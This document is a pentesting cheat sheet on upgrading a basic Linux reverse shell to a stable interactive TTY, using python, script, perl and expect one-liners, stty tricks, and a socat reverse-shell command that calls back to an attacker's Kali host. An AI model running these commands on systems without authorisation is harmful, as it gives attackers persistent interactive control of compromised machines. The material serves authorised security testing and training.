## Shells: Linux Interactive TTY Upgrades

**How to Use:** Basic reverse shells (`/bin/sh`) lack a proper terminal (TTY), so commands like `su`, `sudo`, `nano`, arrow keys, and tab-completion fail (and `Ctrl + C` kills your entire shell). Run these steps inside your reverse shell to spawn and stabilize a full `/bin/bash` terminal.

### Step 1 — Check Available Tools (Target)
```bash
which python3 python script perl expect socat
```

### Step 2 — Spawn a Bash PTY (Target)

**Option A — Using Python (Most Common):**
```bash
# Python 3
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Python 2 (Legacy Systems)
python -c 'import pty; pty.spawn("/bin/bash")'
```

**Option B — If Python is NOT Installed:**
```bash
# Using script (best alternative, pre-installed on most Linux systems)
/usr/bin/script -qc /bin/bash /dev/null

# Using script with /bin/sh (if bash is missing)
/usr/bin/script -qc /bin/sh /dev/null

# Using perl
perl -e 'use POSIX; setsid(); exec "/bin/bash -i";'

# Using expect
expect -c 'spawn /bin/bash; interact'
```

**Option C — Using `socat` (Best Stability — Skip Steps 3 & 4):**
```bash
# Kali listener
socat file:`tty`,raw,echo=0 tcp-listen:<PORT>

# Target reverse shell
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<KALI_IP>:<PORT>
```

### Step 3 — Stabilize TTY (Fix Arrow Keys, Tab-Complete & `Ctrl + C`)
1. Press `Ctrl + Z` on your keyboard to send the reverse shell to the background.
2. Run this on your **Kali terminal** and press `Enter`:
```bash
stty raw -echo; fg
```
> **Note (If it looks blank or stuck):** Do not worry if nothing appears while typing or if the terminal looks frozen after `fg`. Simply press `Enter` once or twice (or `Ctrl + J`) to bring back your prompt.

3. Type `reset` and press `Enter` (if prompted for terminal type, enter `xterm` or `xterm-256color`).
4. Enable terminal colors and clear screen support (**Target**):
```bash
export TERM=xterm-256color
```

### Step 4 — Match Terminal Size (Do this after Step 3)
**Use Case:** Sometimes when you open `nano`, `vim`, or `less`, or type a long command, the text breaks or wraps weirdly on the screen. Matching the rows and columns makes the target shell fit your Kali terminal window properly.

1. Check your terminal size in a **new Kali tab** (or before running `fg`):
```bash
stty size
```
*(Example output: `38 116` — this means 38 rows and 116 columns)*

2. Set that exact size inside your **Target** reverse shell:
```bash
stty rows <ROWS> columns <COLS>
```
*(Example: `stty rows 38 columns 116`)*
